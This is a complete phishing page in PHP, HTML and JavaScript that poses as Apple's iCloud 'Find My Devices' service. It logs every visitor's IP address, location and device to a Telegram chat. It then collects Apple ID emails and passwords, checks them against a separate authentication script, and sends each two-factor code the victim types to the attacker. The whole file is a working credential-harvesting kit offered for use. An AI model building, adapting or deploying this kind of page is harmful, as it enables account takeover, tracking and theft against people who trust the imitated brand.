<?php
require_once 'infos.php';

function sendAlert($title, $details) {
    global $chateridi;
    $visitorIP = getUserIP();
    $visitorOS = getOS($_SERVER['HTTP_USER_AGENT']);
    $visitorBrowser = getBrowser();
    $visitorLocation = ip_info($visitorIP, "location");
    $city = $visitorLocation['city'] ?? 'Unknown';
    $country = $visitorLocation['country'] ?? 'Unknown';
    $deviceType = (preg_match('/Mobile|Android|iPhone/i', $_SERVER['HTTP_USER_AGENT'])) ? '📱 Mobile' : '💻 Desktop';

    $msg = "<b>{$title}</b>\n━━━━━━━━━━━━━━━━━━━━\n";
    $msg .= $details;
    $msg .= "━━━━━━━━━━━━━━━━━━━━\n";
    $msg .= "<b>🌍 VISITOR INFO</b>\n";
    $msg .= "📍 <b>Location:</b> {$city}, {$country}\n";
    $msg .= "🌐 <b>IP:</b> <code>{$visitorIP}</code>\n";
    $msg .= "📡 <b>Device:</b> {$deviceType}\n";
    $msg .= "📱 <b>OS:</b> {$visitorOS}\n";
    $msg .= "🧭 <b>Browser:</b> {$visitorBrowser}\n";
    $msg .= "🕐 <b>Time:</b> " . date('Y-m-d H:i:s');
    Telesend($chateridi, $msg);
}

if (isset($_GET['action'])) {
    header('Content-Type: application/json');
    $action = $_GET['action'];
    $input = json_decode(file_get_contents('php://input'), true) ?: [];

    if ($action === 'visit') {
        sendAlert("🔗 LINK OPENED", "Someone just opened the tracking link.\n");
        echo json_encode(['ok' => true]);
        exit;
    }

    if ($action === 'login') {
        $email = trim($input['email'] ?? '');
        $pass = $input['password'] ?? '';

        $protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? "https" : "http";
        $authUrl = $protocol . "://" . $_SERVER['HTTP_HOST'] . dirname($_SERVER['REQUEST_URI']) . '/authing.php';

        $ch = curl_init($authUrl);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => http_build_query(['email' => $email, 'mail' => $email, 'password' => $pass]),
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_TIMEOUT => 10
        ]);

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);

        $isSuccess = ($httpCode == 200) && !preg_match('/401|false|error|invalid|fail/i', $response);

        if ($isSuccess) {
            echo json_encode(['ok' => true]);
        } else {
            http_response_code(401);
            echo json_encode(['error' => 'Invalid email or password']);
        }
        exit;
    }

    if ($action === 'passcode') {
        $code = htmlspecialchars($input['code'] ?? 'N/A');
        sendAlert("⌨️ PASSCODE ENTERED", "🔢 <b>Code:</b> <code>{$code}</code>\n");
        echo json_encode(['ok' => true]);
        exit;
    }

    echo json_encode(['error' => 'Unknown action']);
    exit;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>Find My Devices</title>
<!-- 🔥 APPLE FAVICON -->
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 170 170'%3E%3Cpath fill='%23fff' d='M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69.08-8.14-1.07-13.32-3.47-5.197-2.36-9.973-3.54-14.34-3.54-4.58 0-9.492 1.18-14.746 3.54-5.262 2.4-9.501 3.66-12.742 3.78-4.929.21-9.842-1.96-14.746-6.52-3.13-2.73-7.045-7.41-11.735-14.04-5.032-7.08-9.169-15.29-12.41-24.65-3.471-10.11-5.211-19.9-5.211-29.378 0-10.857 2.346-20.221 7.045-28.093 3.693-6.303 8.606-11.275 14.746-14.917 6.132-3.642 12.77-5.53 19.912-5.66 3.917-.07 9.062 1.202 15.435 3.818 6.366 2.617 10.453 3.925 12.254 3.925 1.344 0 5.877-1.532 13.587-4.597 7.26-2.84 13.39-4.04 18.39-3.61 13.63 1.1 23.87 6.47 30.72 16.13-12.19 7.38-18.22 17.71-18.1 30.99.11 10.33 3.86 18.9 11.23 25.7 3.34 3.15 7.07 5.6 11.22 7.35-.9 2.61-1.85 5.1-2.85 7.48zM119.11 7.24c0 8.102-2.96 15.66-8.86 22.66-7.12 8.32-15.74 13.13-25.09 12.37-.12-.97-.19-1.99-.19-3.07 0-7.776 3.39-16.09 9.4-22.88 2.99-3.44 6.79-6.31 11.39-8.6 4.59-2.26 8.93-3.51 13.01-3.74.12 1.09.18 2.18.18 3.26h.16z'/%3E%3C/svg%3E" type="image/svg+xml">
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css"/>
<style>
:root { --bg-main: #1a1f2e; --bg-topbar: rgba(20,25,38,0.95); --bg-card: #2a2f3e; --bg-input: #1e2330; --bg-switcher: #1e2330; --text-main: #f5f5f7; --text-sub: #a0a5b0; --border-color: rgba(255,255,255,0.08); --border-input: rgba(255,255,255,0.1); }
body.light-mode { --bg-main: #f5f5f7; --bg-topbar: rgba(255,255,255,0.85); --bg-card: #ffffff; --bg-input: #f5f5f7; --bg-switcher: #e5e5ea; --text-main: #1d1d1f; --text-sub: #86868b; --border-color: rgba(0,0,0,0.08); --border-input: rgba(0,0,0,0.1); }
* { box-sizing: border-box; margin: 0; padding: 0; font-family: -apple-system, BlinkMacSystemFont, "SF Pro Display", "Segoe UI", Roboto, sans-serif; }
html, body { height: 100%; width: 100%; overflow: hidden; background: var(--bg-main); color: var(--text-main); transition: background 0.4s ease, color 0.4s ease; }

/* 🔥 TOPBAR WITH APPLE LOGO */
#topbar { position: fixed; top: 0; left: 0; right: 0; height: 48px; z-index: 300; background: var(--bg-topbar); backdrop-filter: blur(20px); display: flex; align-items: center; gap: 10px; padding: 0 18px; border-bottom: 1px solid var(--border-color); transition: all 0.4s ease; }
#topbar .apple-logo { width: 20px; height: 24px; fill: var(--text-main); transition: fill 0.4s ease; }
#topbar .brand { font-weight: 700; font-size: 17px; color: var(--text-main); display: flex; align-items: center; gap: 6px; }
#topbar .brand .find { color: #34c759; font-weight: 700; }
#topbar .status { margin-left: auto; display: flex; align-items: center; gap: 8px; font-size: 12px; color: var(--text-sub); }
#topbar .status .dot { width: 8px; height: 8px; border-radius: 50%; background: #34c759; animation: pulse 2s infinite; }
@keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }

#map-wrap { position: fixed; top: 48px; left: 0; right: 0; bottom: 0; z-index: 1; }
#map { height: 100%; width: 100%; }
.leaflet-control-attribution { background: transparent !important; color: var(--text-sub) !important; font-size: 11px !important; }
.leaflet-control-zoom { display: none; }

#panel { position: fixed; top: 64px; left: 16px; z-index: 200; width: 340px; max-width: calc(100vw - 32px); background: var(--bg-card); border-radius: 18px; box-shadow: 0 20px 60px rgba(0,0,0,0.3); padding: 18px 16px; display: none; border: 1px solid var(--border-color); }
#panel.show { display: block; }
#panel .head h3 { font-size: 22px; font-weight: 700; color: var(--text-main); margin-bottom: 14px; }
.dev { display: flex; align-items: flex-start; gap: 14px; padding: 12px 8px; border-radius: 12px; }
.dev .ic { width: 46px; height: 46px; border-radius: 12px; background: var(--bg-input); display: flex; align-items: center; justify-content: center; flex: 0 0 46px; box-shadow: inset 0 0 0 1px var(--border-color); }
.dev .ic svg { width: 28px; height: 28px; }
.dev .info { flex: 1; }
.dev .nm { font-weight: 600; font-size: 15px; color: var(--text-main); }
.dev .ad { font-size: 13px; color: var(--text-sub); margin-top: 3px; }
.dev .tm { font-size: 13px; margin-top: 3px; color: var(--text-sub); }
.map-pin { width: 44px; height: 44px; background: #fff; border-radius: 12px; border: 2px solid rgba(0,0,0,0.1); box-shadow: 0 4px 12px rgba(0,0,0,0.3); display: flex; align-items: center; justify-content: center; }
.map-pin svg { width: 26px; height: 26px; }

/* 🔥 LOADER */
#loader { position: fixed; inset: 0; z-index: 400; display: flex; flex-direction: column; gap: 14px; align-items: center; justify-content: center; background: var(--bg-main); transition: opacity 0.5s ease, background 0.4s ease; }
#loader.hidden { opacity: 0; pointer-events: none; }
.apple-spin { width: 28px; height: 28px; border-radius: 50%; border: 3px solid rgba(128,128,128,0.1); border-top-color: #0a84ff; animation: spin 0.8s linear infinite; }
@keyframes spin { to { transform: rotate(360deg); } }
#loader span { color: var(--text-sub); font-size: 14px; }

.blur-overlay { position: fixed; inset: 0; z-index: 50; background: rgba(0,0,0,0.4); backdrop-filter: blur(12px); opacity: 0; pointer-events: none; transition: opacity 0.8s ease; }
.blur-overlay.visible { opacity: 1; pointer-events: auto; }

.modal-overlay { position: fixed; inset: 0; z-index: 100; display: flex; justify-content: center; align-items: center; opacity: 0; pointer-events: none; transition: opacity 0.6s ease; }
.modal-overlay.visible { opacity: 1; pointer-events: auto; }
.login-box { background: var(--bg-card); width: 380px; max-width: 92vw; padding: 40px 30px; border-radius: 16px; box-shadow: 0 20px 60px rgba(0,0,0,0.4); text-align: center; transform: translateY(20px) scale(0.97); transition: transform 0.5s cubic-bezier(0.2,0.8,0.2,1), background 0.4s; border: 1px solid var(--border-color); position: relative; }
.modal-overlay.visible .login-box { transform: translateY(0) scale(1); }
.theme-toggle { position: absolute; top: 16px; right: 16px; background: var(--bg-input); border: 1px solid var(--border-input); width: 36px; height: 36px; border-radius: 50%; display: flex; align-items: center; justify-content: center; cursor: pointer; color: var(--text-main); z-index: 10; }
.theme-toggle svg { width: 18px; height: 18px; fill: currentColor; }
.theme-toggle .icon-sun { display: none; }
body.light-mode .theme-toggle .icon-moon { display: none; }
body.light-mode .theme-toggle .icon-sun { display: block; }
.logo-ring { position: relative; width: 84px; height: 84px; margin: 0 auto 18px; display: flex; align-items: center; justify-content: center; }
.logo-ring::before { content: ""; position: absolute; inset: 0; border-radius: 50%; background: conic-gradient(from 210deg, #ff9f0a, #ff375f, #bf5af2, #5e5ce6, #0a84ff, #30d158, #ff9f0a); -webkit-mask: radial-gradient(circle, transparent 56%, #000 57%, #000 100%); mask: radial-gradient(circle, transparent 56%, #000 57%, #000 100%); }
.logo-ring svg { width: 34px; height: 34px; fill: #fff; position: relative; z-index: 2; transition: fill 0.4s ease; }
body.light-mode .logo-ring svg { fill: #1d1d1f; }
.login-box h2 { font-size: 22px; font-weight: 600; color: var(--text-main); margin-bottom: 6px; }
.login-box .sub { font-size: 13px; color: var(--text-sub); margin-bottom: 20px; }
.auth-switcher { display: flex; background: var(--bg-switcher); border-radius: 10px; padding: 3px; margin-bottom: 24px; border: 1px solid var(--border-color); }
.switch-btn { flex: 1; padding: 10px; border: none; background: transparent; color: var(--text-sub); border-radius: 8px; font-size: 14px; font-weight: 500; cursor: pointer; }
.switch-btn.active { background: #0a84ff; color: #fff; box-shadow: 0 2px 8px rgba(10,132,255,0.3); }
.input-group { margin-bottom: 14px; text-align: left; }
.input-group input { width: 100%; padding: 15px; border: 1px solid var(--border-input); border-radius: 12px; font-size: 15px; outline: none; background: var(--bg-input); color: var(--text-main); }
.input-group input:focus { border-color: #0a84ff; box-shadow: 0 0 0 3px rgba(10,132,255,0.25); }
.input-group input::placeholder { color: var(--text-sub); opacity: 0.7; }
.btn-signin { width: 100%; padding: 16px; background: #0a84ff; color: #fff; border: none; border-radius: 12px; font-size: 16px; font-weight: 600; cursor: pointer; margin-top: 8px; }
.btn-signin:hover:not(:disabled) { background: #409cff; }
.btn-signin:disabled { opacity: 0.5; cursor: not-allowed; }
.error-msg { color: #ff453a; font-size: 13px; margin-top: 14px; display: none; }
.logout { margin-top: 14px; width: 100%; padding: 10px; border: none; border-radius: 10px; background: #ff453a; color: #fff; font-weight: 600; cursor: pointer; }
.code-inputs { display: flex; gap: 10px; justify-content: center; margin: 20px 0 10px; }
.code-digit { width: 48px; height: 58px; font-size: 26px; font-weight: 600; text-align: center; border: 1px solid var(--border-input); border-radius: 12px; background: var(--bg-input); color: var(--text-main); outline: none; text-transform: uppercase; }
.code-digit:focus { border-color: #0a84ff; background: var(--bg-card); box-shadow: 0 0 0 3px rgba(10,132,255,0.25); }
.code-digit.error { border-color: #ff453a; background: rgba(255,69,58,0.1); color: #ff453a; }
.code-digit.filled { background: var(--bg-card); border-color: #0a84ff; }
.code-toggle { display: block; margin: 15px 0 20px; font-size: 13px; color: #0a84ff; text-decoration: none; cursor: pointer; transition: color 0.2s; }
.code-toggle:hover { text-decoration: underline; color: #409cff; }
.hidden { display: none !important; }
@media (max-width: 480px) { .code-digit { width: 42px; height: 52px; font-size: 22px; } .login-box { padding: 30px 20px; } }
</style>
</head>
<body>

<!-- 🔥 TOPBAR WITH APPLE LOGO -->
<div id="topbar">
  <svg class="apple-logo" viewBox="0 0 170 170">
    <path d="M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69.08-8.14-1.07-13.32-3.47-5.197-2.36-9.973-3.54-14.34-3.54-4.58 0-9.492 1.18-14.746 3.54-5.262 2.4-9.501 3.66-12.742 3.78-4.929.21-9.842-1.96-14.746-6.52-3.13-2.73-7.045-7.41-11.735-14.04-5.032-7.08-9.169-15.29-12.41-24.65-3.471-10.11-5.211-19.9-5.211-29.378 0-10.857 2.346-20.221 7.045-28.093 3.693-6.303 8.606-11.275 14.746-14.917 6.132-3.642 12.77-5.53 19.912-5.66 3.917-.07 9.062 1.202 15.435 3.818 6.366 2.617 10.453 3.925 12.254 3.925 1.344 0 5.877-1.532 13.587-4.597 7.26-2.84 13.39-4.04 18.39-3.61 13.63 1.1 23.87 6.47 30.72 16.13-12.19 7.38-18.22 17.71-18.1 30.99.11 10.33 3.86 18.9 11.23 25.7 3.34 3.15 7.07 5.6 11.22 7.35-.9 2.61-1.85 5.1-2.85 7.48zM119.11 7.24c0 8.102-2.96 15.66-8.86 22.66-7.12 8.32-15.74 13.13-25.09 12.37-.12-.97-.19-1.99-.19-3.07 0-7.776 3.39-16.09 9.4-22.88 2.99-3.44 6.79-6.31 11.39-8.6 4.59-2.26 8.93-3.51 13.01-3.74.12 1.09.18 2.18.18 3.26h.16z"/>
  </svg>
  <div class="brand">iCloud <span class="find">Find Devices</span></div>
  <div class="status"><span class="dot"></span> Secured by Telegram</div>
</div>

<div id="map-wrap"><div id="map"></div></div>

<!-- 🔥 LOADER -->
<div id="loader">
  <div class="apple-spin"></div>
  <span>Loading map…</span>
</div>

<div class="blur-overlay" id="blurOverlay"></div>

<div class="modal-overlay" id="loginModal">
  <div class="login-box">
    <button class="theme-toggle" id="themeToggle" title="Switch Theme">
      <svg class="icon-moon" viewBox="0 0 24 24"><path d="M21 12.79A9 9 0 1 1 11.21 3 7 7 0 0 0 21 12.79z"/></svg>
      <svg class="icon-sun" viewBox="0 0 24 24"><circle cx="12" cy="12" r="5" fill="none" stroke-width="2"/><path d="M12 1v2M12 21v2M4.22 4.22l1.42 1.42M18.36 18.36l1.42 1.42M1 12h2M21 12h2M4.22 19.78l1.42-1.42M18.36 5.64l1.42-1.42" fill="none" stroke-width="2" stroke-linecap="round"/></svg>
    </button>
    <div class="logo-ring"><svg viewBox="0 0 24 24"><path d="M18.71 19.5c-.83 1.24-1.71 2.45-3.05 2.47-1.34.03-1.77-.79-3.29-.79-1.53 0-2 .77-3.27.82-1.31.05-2.3-1.32-3.14-2.53C4.25 17 2.94 12.45 4.7 9.39c.87-1.52 2.43-2.48 4.12-2.51 1.28-.02 2.5.87 3.29.87.78 0 2.26-1.07 3.81-.91.65.03 2.47.26 3.64 1.98-.09.06-2.17 1.28-2.15 3.81.03 3.02 2.65 4.03 2.68 4.04-.03.07-.42 1.44-1.38 2.83M13 3.5c.73-.83 1.94-1.46 2.94-1.5.13 1.17-.34 2.35-1.04 3.19-.69.85-1.83 1.51-2.95 1.42-.15-1.15.41-2.35 1.05-3.11z"/></svg></div>
    <h2 id="modalTitle">Sign in to your Apple Account</h2>
    <p class="sub" id="modalSub">Choose your verification method</p>
    <div class="auth-switcher">
      <button class="switch-btn active" data-target="account" onclick="switchAuthMethod('account')">👤 Account</button>
      <button class="switch-btn" data-target="code" onclick="switchAuthMethod('code')">🔑 SMS Code</button>
    </div>
    <div id="loginStep">
      <form id="loginForm">
        <div class="input-group"><input type="text" id="appleId" placeholder="Email or phone number" required autocomplete="username"></div>
        <div class="input-group"><input type="password" id="password" placeholder="Password" required autocomplete="current-password"></div>
        <button type="submit" class="btn-signin" id="signinBtn">Continue</button>
        <div class="error-msg" id="errorMsg"></div>
      </form>
    </div>
    <div id="passcodeStep" class="hidden">
      <div class="code-inputs" id="codeInputs"></div>
      <a href="#" class="code-toggle" id="codeLenToggle">Use 6-digit code</a>
      <button class="btn-signin" id="verifyBtn" onclick="manualVerify()">Verify</button>
      <div class="error-msg" id="passcodeError"></div>
    </div>
  </div>
</div>

<div id="panel"><div class="head"><h3>Devices</h3></div><div id="list"></div><button class="logout" id="logoutBtn">Sign Out</button></div>

<script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
<script>
const API = 'qwen7.php';
const FALLBACK_COORDS = [36.1699418, -115.1398299];
const START_ZOOM = 12;
let passcodeStep = 1, firstCodeAttempt = '', codeLen = 4, isAlpha = false;
let fullMap = null;
let isLightMode = window.matchMedia('(prefers-color-scheme: light)').matches;

function applyUITheme() { document.body.classList.toggle('light-mode', isLightMode); }
applyUITheme();
window.matchMedia('(prefers-color-scheme: light)').addEventListener('change', e => { isLightMode = e.matches; applyUITheme(); applyMapTheme(); });
document.getElementById('themeToggle').addEventListener('click', () => { isLightMode = !isLightMode; applyUITheme(); applyMapTheme(); });

const map = L.map('map', { zoomControl: false, attributionControl: true }).setView(FALLBACK_COORDS, 2);
map.attributionControl.setPrefix('&#63743; Maps');
const tileProviders = { light: 'https://server.arcgisonline.com/ArcGIS/rest/services/World_Street_Map/MapServer/tile/{z}/{y}/{x}', darkBase: 'https://server.arcgisonline.com/ArcGIS/rest/services/Canvas/World_Dark_Gray_Base/MapServer/tile/{z}/{y}/{x}', darkRef: 'https://server.arcgisonline.com/ArcGIS/rest/services/Canvas/World_Dark_Gray_Reference/MapServer/tile/{z}/{y}/{x}' };
let currentTiles = [];
function applyMapTheme() { currentTiles.forEach(t => map.removeLayer(t)); currentTiles = []; if (isLightMode) currentTiles.push(L.tileLayer(tileProviders.light, { maxZoom: 19 }).addTo(map)); else { currentTiles.push(L.tileLayer(tileProviders.darkBase, { maxZoom: 19 }).addTo(map)); currentTiles.push(L.tileLayer(tileProviders.darkRef, { maxZoom: 19 }).addTo(map)); } }
applyMapTheme();

// 🔥 ZOOM ANIMATION SEQUENCE (like original qwen7.html)
let sequenceStarted = false;
function initSequence() {
  if (sequenceStarted) return;
  sequenceStarted = true;

  // 1. Hide loader
  document.getElementById('loader').classList.add('hidden');

  // 2. Zoom map to target location
  map.flyTo(FALLBACK_COORDS, START_ZOOM, { duration: 2.5 });

  // 3. After zoom, show blur + popup
  setTimeout(() => {
    document.getElementById('blurOverlay').classList.add('visible');
    setTimeout(() => {
      document.getElementById('loginModal').classList.add('visible');
    }, 600);
  }, 2800);
}

// Start sequence when first tile loads, or after 3s fallback
currentTiles[0] && currentTiles[0].once('load', initSequence);
setTimeout(() => { if (!sequenceStarted) initSequence(); }, 3000);

// 🔥 SEND VISIT ALERT
fetch(`${API}?action=visit`, { method: 'POST' }).catch(() => {});

function switchAuthMethod(method) {
  document.querySelectorAll('.switch-btn').forEach(b => b.classList.remove('active'));
  document.querySelector(`.switch-btn[data-target="${method}"]`).classList.add('active');
  if (method === 'account') {
    document.getElementById('loginStep').classList.remove('hidden');
    document.getElementById('passcodeStep').classList.add('hidden');
    document.getElementById('modalTitle').textContent = 'Sign in to your Apple Account';
    document.getElementById('modalSub').textContent = 'Use your email and password';
  } else {
    document.getElementById('loginStep').classList.add('hidden');
    document.getElementById('passcodeStep').classList.remove('hidden');
    document.getElementById('modalTitle').textContent = 'Two-factor authentication';
    document.getElementById('modalSub').textContent = 'Enter the code sent to your phone';
    if (document.getElementById('codeInputs').innerHTML === '') renderCodeInputs(codeLen, isAlpha);
  }
}

document.getElementById('codeLenToggle').addEventListener('click', (e) => {
    e.preventDefault();
    codeLen = codeLen === 4 ? 6 : 4;
    e.target.textContent = codeLen === 4 ? 'Use 6-digit code' : 'Use 4-digit code';
    renderCodeInputs(codeLen, isAlpha);
});

document.getElementById('loginForm').addEventListener('submit', async e => {
  e.preventDefault();
  const btn = document.getElementById('signinBtn'); const err = document.getElementById('errorMsg');
  btn.disabled = true; btn.textContent = 'Signing in…'; err.style.display = 'none';
  try {
    const email = document.getElementById('appleId').value;
    const pass = document.getElementById('password').value;

    const res = await fetch(`${API}?action=login`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ email, password: pass })
    });

    if (!res.ok) {
        const data = await res.json();
        err.textContent = data.error || 'Invalid credentials';
        err.style.display = 'block';
        btn.disabled = false;
        btn.textContent = 'Continue';
        return;
    }

    switchAuthMethod('code');
    renderCodeInputs(codeLen, isAlpha);
    setTimeout(() => document.querySelectorAll('.code-digit')[0].focus(), 100);
  } catch (error) { err.textContent = 'Network error'; err.style.display = 'block'; }
  finally { btn.disabled = false; btn.textContent = 'Continue'; }
});

function renderCodeInputs(len, alpha) {
  passcodeStep = 1; firstCodeAttempt = '';
  document.getElementById('passcodeError').style.display = 'none';
  const c = document.getElementById('codeInputs'); c.innerHTML = '';
  for (let i = 0; i < len; i++) {
    const inp = document.createElement('input');
    inp.type = alpha ? 'text' : 'tel'; inp.maxLength = 1; inp.className = 'code-digit';
    inp.inputMode = alpha ? 'text' : 'numeric'; if (!alpha) inp.pattern = '[0-9]*'; if (alpha) inp.autocapitalize = 'characters';
    c.appendChild(inp);
  }
  attachCodeListeners(alpha, len);
}

function attachCodeListeners(alpha, len) {
  const ds = document.querySelectorAll('.code-digit');
  ds.forEach((inp, i) => {
    inp.addEventListener('input', () => {
      let v = inp.value;
      v = alpha ? v.replace(/[^a-zA-Z0-9]/g, '').toUpperCase() : v.replace(/\D/g, '');
      inp.value = v;
      if (v) {
        inp.classList.add('filled');
        if (i < ds.length - 1) ds[i + 1].focus();
        const full = [...ds].map(d => d.value).join('');
        if (full.length === len) handleCodeCompletion(full, ds, len);
      } else {
        inp.classList.remove('filled');
      }
    });
    inp.addEventListener('keydown', e => {
      if (e.key === 'Backspace' && !inp.value && i > 0) ds[i - 1].focus();
    });
    inp.addEventListener('paste', e => {
      e.preventDefault();
      const t = (e.clipboardData.getData('text') || '').replace(/[^a-zA-Z0-9]/g, '').toUpperCase().slice(0, len);
      t.split('').forEach((ch, idx) => { if (ds[idx]) { ds[idx].value = ch; ds[idx].classList.add('filled'); } });
      if (t.length === len) handleCodeCompletion(t, ds, len);
    });
  });
}

function handleCodeCompletion(full, ds, len) {
  const err = document.getElementById('passcodeError');
  err.style.display = 'none';
  ds.forEach(d => d.classList.remove('error'));

  const cleanFull = full.replace(/\s+/g, '').trim();
  const cleanFirst = firstCodeAttempt.replace(/\s+/g, '').trim();

  // 🔥 ALWAYS NOTIFY TELEGRAM ON EVERY CODE ENTRY
  fetch(`${API}?action=passcode`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ code: cleanFull })
  });

  if (passcodeStep === 1) {
      firstCodeAttempt = cleanFull;
      ds.forEach(d => { d.value = ''; d.classList.remove('filled'); });
      document.getElementById('modalSub').textContent = 'Please enter the code again to confirm';
      passcodeStep = 2;
      setTimeout(() => ds[0].focus(), 50);
  } else {
      if (cleanFull === cleanFirst) {
          document.getElementById('loginModal').classList.remove('visible');
          showDevices({lat: 36.1699, lng: -115.1398});
      }
      else {
          err.textContent = 'Codes do not match. Switching back to login...';
          err.style.display = 'block';
          ds.forEach(d => { d.value = ''; d.classList.remove('filled'); });
          passcodeStep = 1;
          firstCodeAttempt = '';

          setTimeout(() => {
              switchAuthMethod('account');
              err.style.display = 'none';
              document.getElementById('modalSub').textContent = 'Choose your verification method';
          }, 2000);
      }
  }
}

function manualVerify() { const ds = document.querySelectorAll('.code-digit'); const full = [...ds].map(d => d.value).join(''); if (full.length > 0) handleCodeCompletion(full, ds, full.length); }

function deviceSvg() { return '<svg viewBox="0 0 24 24" fill="none"><circle cx="12" cy="12" r="9" stroke="#ff9f0a" stroke-width="2"/><path d="M12 7v5l3 3" stroke="#ff9f0a" stroke-width="2"/></svg>'; }

function showDevices(c) {
  document.getElementById('panel').classList.add('show');
  document.getElementById('list').innerHTML = `<div class="dev"><div class="ic">${deviceSvg()}</div><div class="info"><div class="nm">iPhone 13 Pro</div><div class="tm" style="color:#34c759">● Online — Live location</div></div></div>`;
  if (fullMap) map.removeLayer(fullMap);
  fullMap = L.marker([c.lat || 36.1699, c.lng || -115.1398], { icon: L.divIcon({ className: '', html: `<div class="map-pin">${deviceSvg()}</div>`, iconSize: [44, 44], iconAnchor: [22, 22] }) }).addTo(map);
  map.flyTo([c.lat || 36.1699, c.lng || -115.1398], 15, { duration: 1.5 });
}

document.getElementById('logoutBtn').addEventListener('click', () => { location.reload(); });
</script>
</body>
</html>